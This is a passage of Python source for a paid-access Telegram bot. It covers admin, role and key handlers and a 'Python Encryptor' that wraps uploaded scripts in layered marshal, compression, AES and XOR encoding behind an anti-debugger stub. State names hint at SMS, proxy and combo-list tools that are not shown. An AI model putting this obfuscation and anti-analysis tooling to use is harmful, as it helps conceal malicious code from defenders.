async def revoke_access(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        return
    
    AWAITING_REVOKE_USER.add(user_id)
    message_text = "🔴 Revoke Access 🔴\n\nSend the *User ID* to revoke access:\n\n⚠️ Cannot revoke admin access."
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_revoke_user(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_REVOKE_USER:
        return
    
    try:
        target_id = int(update.message.text.strip())
        
        if target_id == ADMIN_ID:
            await update.message.reply_text("❌ Cannot revoke admin access!", parse_mode="Markdown")
        elif target_id in USER_ACCESS:
            del USER_ACCESS[target_id]
            USER_ROLES[target_id] = "user"
            save_access()
            await update.message.reply_text(f"✅ Access revoked for `{target_id}`", parse_mode="Markdown")
        else:
            await update.message.reply_text(f"❌ User `{target_id}` not found.", parse_mode="Markdown")
    except ValueError:
        await update.message.reply_text("❌ Invalid User ID!", parse_mode="Markdown")
    
    AWAITING_REVOKE_USER.discard(user_id)
    await admin_panel(update, context)

# ==================== SEND ANNOUNCEMENT ====================
async def send_announcement(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        return
    
    AWAITING_ANNOUNCEMENT.add(user_id)
    message_text = "📣 Broadcast Announcement 📣\n\nSend the message to broadcast to all users:"
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_announcement(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_ANNOUNCEMENT:
        return
    
    announcement = update.message.text
    sent = 0
    failed = 0
    
    progress = await update.message.reply_text("📡 Broadcasting...", parse_mode="Markdown")
    
    for uid in USER_ACCESS.keys():
        try:
            await context.bot.send_message(
                chat_id=int(uid),
                text=f"📢 *Announcement*\n\n{announcement}\n\n— {BOT_DISPLAY_NAME}",
                parse_mode="Markdown"
            )
            sent += 1
            await asyncio.sleep(0.1)
        except:
            failed += 1
    
    await progress.edit_text(f"✅ Sent to {sent} users\n❌ Failed: {failed}", parse_mode="Markdown")
    AWAITING_ANNOUNCEMENT.discard(user_id)
    await admin_panel(update, context)

# ==================== DATABASE STATUS ====================
async def database_status(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        return
        
    db_stats, total_lines = get_database_stats()
    
    status_text = "💾 *Database Status*\n\n"
    for db_name, count in db_stats.items():
        status = "🟢" if count > 1000 else "🟡" if count > 100 else "🔴" if count > 0 else "⚪"
        status_text += f"{status} {db_name}: {count:,}\n"
    
    status_text += f"\n📊 Total: {total_lines:,} lines"
    
    keyboard = [[InlineKeyboardButton("⬅️ Back", callback_data="show_admin_panel")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(status_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(status_text, reply_markup=reply_markup, parse_mode="Markdown")

# ==================== DELETE SINGLE KEY ====================
async def prompt_delete_single_key(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await current_message.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        return

    AWAITING_DELETE_KEY.add(user_id)
    message_text = "🗑️ Delete Key 🗑️\n\nSend the exact key to delete (e.g., `Kai-123456`):"
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_delete_key(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_DELETE_KEY:
        return

    key = update.message.text.strip()

    if key in ACCESS_KEYS:
        del ACCESS_KEYS[key]
        save_access()
        await update.message.reply_text(f"✅ Deleted key: `{key}`", parse_mode="Markdown")
    elif key in USED_KEYS:
        USED_KEYS.discard(key)
        save_access()
        await update.message.reply_text(f"✅ Removed used key: `{key}`", parse_mode="Markdown")
    else:
        await update.message.reply_text(f"❌ Key `{key}` not found.", parse_mode="Markdown")
    
    AWAITING_DELETE_KEY.discard(user_id)
    await admin_panel(update, context)

# ==================== MAINTENANCE MODE ====================
async def show_maintenance_options(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await current_message.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        return

    status = "✅ ON" if MAINTENANCE_MODE else "❌ OFF"
    message_text = f"🛠️ *Maintenance Mode*: {status}\n\nSelect action:"
    
    keyboard = [
        [InlineKeyboardButton("✅ Turn ON", callback_data="admin_turn_on_maintenance")],
        [InlineKeyboardButton("❌ Turn OFF", callback_data="admin_turn_off_maintenance")],
        [InlineKeyboardButton("⬅️ Back", callback_data="show_admin_panel")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def admin_turn_on_maintenance(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        await update.callback_query.answer("❌ Access Denied!", show_alert=True)
        return
    
    global MAINTENANCE_MODE
    if not MAINTENANCE_MODE:
        MAINTENANCE_MODE = True
        await update.callback_query.answer("Maintenance Mode ON", show_alert=True)
        await update.callback_query.message.edit_text("🛠️ Maintenance Mode: ON ✅", parse_mode="Markdown")
    else:
        await update.callback_query.answer("Already ON", show_alert=True)
    
    await admin_panel(update, context)

async def admin_turn_off_maintenance(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        await update.callback_query.answer("❌ Access Denied!", show_alert=True)
        return
    
    global MAINTENANCE_MODE
    if MAINTENANCE_MODE:
        MAINTENANCE_MODE = False
        await update.callback_query.answer("Maintenance Mode OFF", show_alert=True)
        await update.callback_query.message.edit_text("🛠️ Maintenance Mode: OFF ❌", parse_mode="Markdown")
    else:
        await update.callback_query.answer("Already OFF", show_alert=True)
    
    await admin_panel(update, context)

# ==================== ROLE MANAGEMENT ====================
async def admin_manage_roles(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        return

    keyboard = [
        [InlineKeyboardButton("📝 Assign Role", callback_data="admin_prompt_role_user_id")],
        [InlineKeyboardButton("⬅️ Back", callback_data="show_admin_panel")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text("👥 *Manage Roles*\n\nSelect action:", reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text("👥 *Manage Roles*\n\nSelect action:", reply_markup=reply_markup, parse_mode="Markdown")

async def admin_prompt_role_user_id(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "owner"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! Owner only.", parse_mode="Markdown")
        return

    AWAITING_ROLE_USER_ID.add(user_id)
    message_text = "📝 *Assign Role*\n\nSend the User ID (numbers only):"
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_role_user_id_input(update: Update, context: CallbackContext):
    admin_id = update.message.from_user.id
    if admin_id not in AWAITING_ROLE_USER_ID:
        return
    
    try:
        target_id = int(update.message.text.strip())
        
        if target_id == ADMIN_ID:
            await update.message.reply_text("❌ Cannot change owner role!", parse_mode="Markdown")
            AWAITING_ROLE_USER_ID.discard(admin_id)
            await admin_manage_roles(update, context)
            return

        AWAITING_ROLE_USER_ID.discard(admin_id)
        AWAITING_ROLE_SELECTION[admin_id] = target_id
        
        keyboard = [
            [InlineKeyboardButton("👤 User", callback_data=f"assign_role:{target_id}:user")],
            [InlineKeyboardButton("💼 Reseller", callback_data=f"assign_role:{target_id}:reseller")],
            [InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await update.message.reply_text(f"Set role for `{target_id}`:", reply_markup=reply_markup, parse_mode="Markdown")

    except ValueError:
        await update.message.reply_text("❌ Invalid User ID!", parse_mode="Markdown")
        AWAITING_ROLE_USER_ID.discard(admin_id)
        await admin_manage_roles(update, context)

async def admin_assign_selected_role(update: Update, context: CallbackContext):
    query = update.callback_query
    admin_id = query.from_user.id
    await query.answer()

    if admin_id not in AWAITING_ROLE_SELECTION:
        await query.message.edit_text("⚠️ Session expired!", parse_mode="Markdown")
        return
    
    _, target_id_str, new_role = query.data.split(":")
    target_id = int(target_id_str)

    if new_role not in ["user", "reseller", "owner"]:
        await query.message.edit_text("❌ Invalid role!", parse_mode="Markdown")
        AWAITING_ROLE_SELECTION.pop(admin_id, None)
        await admin_manage_roles(update, context)
        return

    if target_id == ADMIN_ID and new_role != "owner":
        await query.message.edit_text("❌ Cannot change owner role!", parse_mode="Markdown")
        AWAITING_ROLE_SELECTION.pop(admin_id, None)
        await admin_manage_roles(update, context)
        return
    
    USER_ROLES[target_id] = new_role
    if target_id not in USER_ACCESS:
        USER_ACCESS[target_id] = 0
        if target_id not in USER_STATS:
            USER_STATS[target_id] = {"generations": 0, "last_active": None}

    save_access()
    
    await query.message.edit_text(f"✅ Role assigned: `{target_id}` → {new_role.capitalize()}", parse_mode="Markdown")
    AWAITING_ROLE_SELECTION.pop(admin_id, None)
    await admin_manage_roles(update, context)

# ==================== FEEDBACK ====================
async def prompt_feedback(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        return

    user_id = update.effective_user.id
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot under maintenance!", show_alert=True)
            await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        else:
            await current_message.reply_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    AWAITING_FEEDBACK.add(user_id)
    message_text = "💬 *Send Feedback*\n\nShare your thoughts, feature requests, or bug reports:\n\n📝 Type your message below:"
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_feedback(update: Update, context: CallbackContext):
    user_id = update.effective_user.id
    if user_id not in AWAITING_FEEDBACK:
        return

    user = update.effective_user
    feedback_text = update.message.text
    
    header = f"💬 *New Feedback*\n\n👤 User: @{user.username or 'N/A'} (`{user_id}`)\n📅 Date: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M')}\n\n📝 *Message:*\n{feedback_text}"
    
    try:
        await context.bot.send_message(chat_id=ADMIN_ID, text=header, parse_mode="Markdown")
        await update.message.reply_text("✅ Feedback sent! Thank you!", parse_mode="Markdown")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {e}", parse_mode="Markdown")
    
    AWAITING_FEEDBACK.discard(user_id)
    await start(update, context)

# ==================== PROMPT FOR KEY ====================
async def prompt_for_key(update: Update, context: CallbackContext):
    current_message: Message = update.callback_query.message if update.callback_query else update.message

    user_id = update.effective_user.id
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot under maintenance!", show_alert=True)
            await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        else:
            await current_message.reply_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return

    AWAITING_KEY_INPUT.add(user_id)
    message_text = "🔑 *Enter Access Key*\n\nSend your key (e.g., `Kai-123456`):"
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_enter_key(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_KEY_INPUT:
        return

    key = update.message.text.strip()
    
    if key in ACCESS_KEYS:
        key_data = ACCESS_KEYS[key]
        
        if key_data.get("days") == 999999:
            expires_at = None
            expiry_text = "🌟 Lifetime"
        else:
            days = key_data.get("days", 30)
            expires_at = (datetime.datetime.now() + datetime.timedelta(days=days)).timestamp()
            expiry_text = f"{days} days"
        
        USER_ACCESS[user_id] = expires_at
        if user_id not in USER_STATS:
            USER_STATS[user_id] = {"generations": 0, "last_active": datetime.datetime.now().isoformat()}
       
        del ACCESS_KEYS[key]
        USED_KEYS.add(key)
        save_access()

        await update.message.reply_text(f"🎉 *Access Granted!*\n\n✅ {expiry_text} premium access activated!\n\nStart generating now!", parse_mode="Markdown")
        AWAITING_KEY_INPUT.discard(user_id)
        logging.info(f"User {user_id} activated key {key}")
        
    elif key in USED_KEYS:
        await update.message.reply_text("❌ Key already used!", parse_mode="Markdown")
        AWAITING_KEY_INPUT.discard(user_id)
    else:
        await update.message.reply_text("❌ Invalid key! Contact @Tanongmoto", parse_mode="Markdown")

# ==================== CANCEL ACTION ====================
async def cancel_action(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    
    for state_set in [AWAITING_KEY_INPUT, AWAITING_REVOKE_USER, AWAITING_ANNOUNCEMENT, AWAITING_KEY_DURATION,
                      AWAITING_DELETE_KEY, AWAITING_KEY_COUNT, AWAITING_FEEDBACK, AWAITING_SMS_NUMBER,
                      AWAITING_SMS_AMOUNT, AWAITING_PROXY_FILE, AWAITING_PROXY_OUTPUT, AWAITING_PROXY_TIMEOUT,
                      AWAITING_PROXY_THREADS, AWAITING_SEARCH_KEYWORD, AWAITING_SEARCH_LINES, AWAITING_ROBLOX_FILE,
                      AWAITING_LOOKUP_ROLE, AWAITING_LOOKUP_ZONE, AWAITING_UPLOAD_DATABASE, AWAITING_UPLOAD_FILE,
                      AWAITING_COMBO_FILE1, AWAITING_COMBO_FILE2, AWAITING_COMBO_OUTPUT, AWAITING_URL_FILE,
                      AWAITING_URL_OUTPUT, AWAITING_DUPLICATE_FILE, AWAITING_DUPLICATE_OUTPUT, AWAITING_TOOL_UPLOAD,
                      AWAITING_TOOL_NAME, AWAITING_SPLIT_FILE, AWAITING_SPLIT_LINES, AWAITING_ROLE_USER_ID]:
        state_set.discard(user_id)
    
    AWAITING_ROLE_SELECTION.pop(user_id, None)
    context.user_data.clear()
    
    if update.callback_query:
        await update.callback_query.answer("Cancelled", show_alert=False)
        await start(update, context, edit_message_id=current_message.message_id)
    else:
        await start(update, context)

# ==================== BACK TO MAIN MENU ====================
async def back_to_main_menu(update: Update, context: CallbackContext):
    await cancel_action(update, context)

# ==================== ENCRYPTION HANDLERS ====================
ENCRYPTION_METHODS_DISPLAY = {
    1: "Marshal Only", 2: "Zlib Only", 3: "Base16 Only", 4: "Base32 Only", 5: "Base64 Only",
    6: "Lzma Only", 7: "Gzip Only", 8: "Zlib + Base16", 9: "Zlib + Base32", 10: "Zlib + Base64",
    11: "Gzip + Base16", 12: "Gzip + Base32", 13: "Gzip + Base64", 14: "Lzma + Base16",
    15: "Lzma + Base32", 16: "Lzma + Base64", 17: "Marshal + Zlib", 18: "Marshal + Gzip",
    19: "Marshal + Lzma", 20: "Marshal + Base16", 21: "Marshal + Base32", 22: "Marshal + Base64",
    23: "Marshal + Zlib + B16", 24: "Marshal + Zlib + B32", 25: "Marshal + Zlib + B64",
    26: "Marshal + Lzma + B16", 27: "Marshal + Lzma + B32", 28: "Marshal + Lzma + B64",
    29: "Marshal + Gzip + B16", 30: "Marshal + Gzip + B32", 31: "Marshal + Gzip + B64",
    32: "Marshal + Zlib + Lzma + B16", 33: "Marshal + Zlib + Lzma + B32", 34: "Marshal + Zlib + Lzma + B64",
    35: "Marshal + Zlib + Gzip + B16", 36: "Marshal + Zlib + Gzip + B32", 37: "Marshal + Zlib + Gzip + B64",
    38: "Marshal + Zlib + Lzma + Gzip + B16", 39: "Marshal + Zlib + Lzma + Gzip + B32",
    40: "Marshal + Zlib + Lzma + Gzip + B64", 41: "Simple Encoder",
    42: "Strong Encoder (AES + Marshal + Zlib + Lzma + B64)",
    44: "Ultra Strong Encoder (AES + Marshal + Zlib + Lzma + Gzip + B64 + XOR)",
}

ENCRYPTION_METHODS_PER_PAGE = 8

def build_encryption_keyboard(page: int = 0):
    keyboard = []
    
    all_method_keys = sorted([k for k in ENCRYPTION_METHODS_DISPLAY.keys() if k != 43])
    total_methods = len(all_method_keys)
    
    start_index = page * ENCRYPTION_METHODS_PER_PAGE
    end_index = start_index + ENCRYPTION_METHODS_PER_PAGE
    
    current_page_methods = all_method_keys[start_index:end_index]

    for method_num in current_page_methods:
        button_text = ENCRYPTION_METHODS_DISPLAY[method_num]
        callback_data = f"enc_method_{method_num}"
        keyboard.append([InlineKeyboardButton(f"✨ {method_num}. {button_text}", callback_data=callback_data)])
    
    navigation_row = []
    if page > 0:
        navigation_row.append(InlineKeyboardButton("⬅️ Previous", callback_data=f"enc_page_{page - 1}"))
    
    total_pages = (total_methods + ENCRYPTION_METHODS_PER_PAGE - 1) // ENCRYPTION_METHODS_PER_PAGE
    navigation_row.append(InlineKeyboardButton(f"Page {page + 1}/{total_pages}", callback_data="enc_current_page_noop"))
    
    if end_index < total_methods:
        navigation_row.append(InlineKeyboardButton("Next ➡️", callback_data=f"enc_page_{page + 1}"))
    
    if navigation_row:
        keyboard.append(navigation_row)

    keyboard.append([InlineKeyboardButton("❌ Cancel Encryption", callback_data="cancel_encryption_conv")])
    
    return InlineKeyboardMarkup(keyboard)

SELECTING_ENC_METHOD, SELECTING_ENC_COUNT, UPLOADING_ENC_FILE = range(3)

async def start_encryption(update: Update, context: CallbackContext) -> int:
    current_message: Message = update.callback_query.message if update.callback_query else update.message
    if not current_message:
        return ConversationHandler.END

    user_id = update.effective_user.id
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot under maintenance!", show_alert=True)
            await current_message.edit_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        else:
            await current_message.reply_text("🛠️ Maintenance Mode Active\n\nPlease try again later!", parse_mode="Markdown")
        return ConversationHandler.END

    if not has_access(user_id):
        if update.callback_query:
            await current_message.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text("🔒 Premium Access Required!\n\nContact @Tanongmoto to purchase access.", parse_mode="Markdown")
        else:
            await current_message.reply_text("🔒 Premium Access Required!\n\nContact @Tanongmoto to purchase access.", parse_mode="Markdown")
        return ConversationHandler.END

    context.user_data['enc_page'] = 0
    reply_markup = build_encryption_keyboard(0)
    message_text = "🔐 *Python Encryptor*\n\nChoose an encryption method:"
    
    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode='Markdown')
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode='Markdown')
    return SELECTING_ENC_METHOD

async def enc_handle_pagination(update: Update, context: CallbackContext) -> int:
    query = update.callback_query
    await query.answer()
    try:
        new_page = int(query.data.split('_')[2])
    except (IndexError, ValueError):
        return SELECTING_ENC_METHOD

    context.user_data['enc_page'] = new_page
    await query.message.edit_reply_markup(reply_markup=build_encryption_keyboard(new_page))
    return SELECTING_ENC_METHOD

async def handle_enc_method_callback(update: Update, context: CallbackContext) -> int:
    query = update.callback_query
    await query.answer()
    try:
        method = int(query.data.replace("enc_method_", ""))
        if not (1 <= method <= 44 and method != 43):
            raise ValueError
        context.user_data['enc_method'] = method
        await query.message.edit_text(f"✅ Method: {method}. {ENCRYPTION_METHODS_DISPLAY.get(method)}\n\nEnter encode count (1-10):", parse_mode='Markdown')
        return SELECTING_ENC_COUNT
    except:
        await query.message.edit_text("❌ Invalid method!", parse_mode='Markdown')
        return SELECTING_ENC_METHOD

async def select_enc_method(update: Update, context: CallbackContext) -> int:
    try:
        method = int(update.message.text)
        if not (1 <= method <= 44 and method != 43):
            raise ValueError
        context.user_data['enc_method'] = method
        await update.message.reply_text(f"✅ Method: {method}\n\nEnter encode count (1-10):", parse_mode='Markdown')
        return SELECTING_ENC_COUNT
    except:
        await update.message.reply_text("❌ Invalid method number!", parse_mode='Markdown')
        return SELECTING_ENC_METHOD

async def select_enc_count(update: Update, context: CallbackContext) -> int:
    try:
        count = int(update.message.text)
        if not (1 <= count <= 10):
            raise ValueError
        context.user_data['enc_count'] = count
        await update.message.reply_text(f"✅ Encode count: {count}\n\nNow upload your Python (.py) file:", parse_mode='Markdown')
        return UPLOADING_ENC_FILE
    except:
        await update.message.reply_text("❌ Enter a number between 1-10!", parse_mode='Markdown')
        return SELECTING_ENC_COUNT

async def handle_enc_file_upload(update: Update, context: CallbackContext) -> int:
    if not update.message.document or not update.message.document.file_name.endswith('.py'):
        await update.message.reply_text("❌ Please upload a .py file!", parse_mode='Markdown')
        return UPLOADING_ENC_FILE

    method = context.user_data.get('enc_method')
    count = context.user_data.get('enc_count')
    if not method or not count:
        await update.message.reply_text("Session expired. Start over with /start", parse_mode='Markdown')
        return ConversationHandler.END

    await update.message.reply_text(f"🔒 Encrypting... (Method {method}, {count} layers)", parse_mode='Markdown')
    
    try:
        file = await update.message.document.get_file()
        content = await file.download_as_bytearray()
        script = content.decode('utf-8')
        
        result = await encrypt_data_async(script, method, count)
        
        if method == 44:
            encrypted_data, xor_key = result
            decoder = generate_decoder_stub(44, AES_KEY, xor_key)
            final = f"{anti_debug_code()}\n{decoder.format(repr(encrypted_data))}"
        else:
            encrypted_data = result
            decoder = generate_decoder_stub(method, AES_KEY if method == 42 else None)
            final = f"{anti_debug_code()}\n{decoder.format(repr(encrypted_data))}"
        
        output_name = f"{os.path.splitext(update.message.document.file_name)[0]}_enc.py"
        
        await update.message.reply_document(
            document=InputFile(final.encode(), filename=output_name),
            caption=f"✅ Encrypted! Method {method}, {count} layers.\n\n@Tanongmoto",
            parse_mode='Markdown'
        )
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {e}", parse_mode='Markdown')
    
    context.user_data.clear()
    return ConversationHandler.END

async def cancel_encryption_conv(update: Update, context: CallbackContext) -> int:
    query = update.callback_query
    await query.answer()
    context.user_data.clear()
    await query.message.edit_text("❌ Encryption cancelled.", parse_mode='Markdown')
    return ConversationHandler.END

async def fallback_encryption_text(update: Update, context: CallbackContext) -> int:
    await update.message.reply_text("❌ Invalid input. Use the buttons or /cancel.", parse_mode='Markdown')
    return SELECTING_ENC_METHOD

async def fallback_encryption_document(update: Update, context: CallbackContext) -> int:
    await update.message.reply_text("❌ Please follow the prompts.", parse_mode='Markdown')
    return ConversationHandler.END

# ==================== ENCRYPTION FUNCTIONS ====================
def anti_debug_code():
    return """
import sys
if hasattr(sys, 'gettrace') and sys.gettrace():
    sys.exit("[!] Debugger Detected!")
"""

def aes_encrypt(data):
    cipher = AES.new(hashlib.sha256(AES_KEY).digest()[:32], AES.MODE_EAX)
    ciphertext, tag = cipher.encrypt_and_digest(data)
    return cipher.nonce + tag + ciphertext

def aes_decrypt(data, key):
    nonce = data[:16]
    tag = data[16:32]
    ciphertext = data[32:]
    cipher = AES.new(hashlib.sha256(key).digest()[:32], AES.MODE_EAX, nonce)
    return cipher.decrypt_and_verify(ciphertext, tag)

async def encrypt_data_async(data_content: str, method: int, encode_count: int):
    data_content = data_content.replace('\x00', '')
    original_bytes = data_content.encode('utf-8')

    processed_data = original_bytes
    xor_key_for_decoder = None

    marshal_methods = [1, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 42, 44]
    if method in marshal_methods:
        try:
            compiled_code = compile(data_content, '<x>', 'exec')
            processed_data = marshal.dumps(compiled_code)
        except SyntaxError as e:
            logging.error(f"SyntaxError during initial compile of Python code: {e}")
            raise
        except Exception as e:
            logging.error(f"Unexpected error during initial compile/marshal: {e}")
            raise

    final_output_data = processed_data

    for iteration in range(encode_count):
        current_data_for_iteration = final_output_data

        try:
            if method == 1:
                pass
            elif method == 2:
                final_output_data = zlib.compress(current_data_for_iteration)
            elif method == 3:
                final_output_data = base64.b16encode(current_data_for_iteration)
            elif method == 4:
                final_output_data = base64.b32encode(current_data_for_iteration)
            elif method == 5:
                final_output_data = base64.b64encode(current_data_for_iteration)
            elif method == 6:
                final_output_data = lzma.compress(current_data_for_iteration)
            elif method == 7:
                final_output_data = gzip.compress(current_data_for_iteration)
            elif method == 8:
                final_output_data = base64.b16encode(zlib.compress(current_data_for_iteration))
            elif method == 9:
                final_output_data = base64.b32encode(zlib.compress(current_data_for_iteration))
            elif method == 10:
                final_output_data = base64.b64encode(zlib.compress(current_data_for_iteration))
            elif method == 11:
                final_output_data = base64.b16encode(gzip.compress(current_data_for_iteration))
            elif method == 12:
                final_output_data = base64.b32encode(gzip.compress(current_data_for_iteration))
            elif method == 13:
                final_output_data = base64.b64encode(gzip.compress(current_data_for_iteration))
            elif method == 14:
                final_output_data = base64.b16encode(lzma.compress(current_data_for_iteration))
            elif method == 15:
                final_output_data = base64.b32encode(lzma.compress(current_data_for_iteration))
            elif method == 16:
                final_output_data = base64.b64encode(lzma.compress(current_data_for_iteration))
            elif method in [17, 18, 19]:
                if method == 17: final_output_data = zlib.compress(current_data_for_iteration)
                elif method == 18: final_output_data = gzip.compress(current_data_for_iteration)
                elif method == 19: final_output_data = lzma.compress(current_data_for_iteration)
            elif method in [20, 21, 22]:
                if method == 20: final_output_data = base64.b16encode(current_data_for_iteration)
                elif method == 21: final_output_data = base64.b32encode(current_data_for_iteration)
                elif method == 22: final_output_data = base64.b64encode(current_data_for_iteration)
            elif method == 23:
                final_output_data = base64.b16encode(zlib.compress(current_data_for_iteration))
            elif method == 24:
                final_output_data = base64.b32encode(zlib.compress(current_data_for_iteration))
            elif method == 25:
                final_output_data = base64.b64encode(zlib.compress(current_data_for_iteration))
            elif method == 26:
                final_output_data = base64.b16encode(lzma.compress(current_data_for_iteration))
            elif method == 27:
                final_output_data = base64.b32encode(lzma.compress(current_data_for_iteration))
            elif method == 28:
                final_output_data = base64.b64encode(lzma.compress(current_data_for_iteration))
            elif method == 29:
                final_output_data = base64.b16encode(gzip.compress(current_data_for_iteration))
            elif method == 30:
                final_output_data = base64.b32encode(gzip.compress(current_data_for_iteration))
            elif method == 31:
                final_output_data = base64.b64encode(gzip.compress(current_data_for_iteration))
            elif method == 32:
                compressed_intermediate = zlib.compress(current_data_for_iteration)
                lzma_intermediate = lzma.compress(compressed_intermediate)
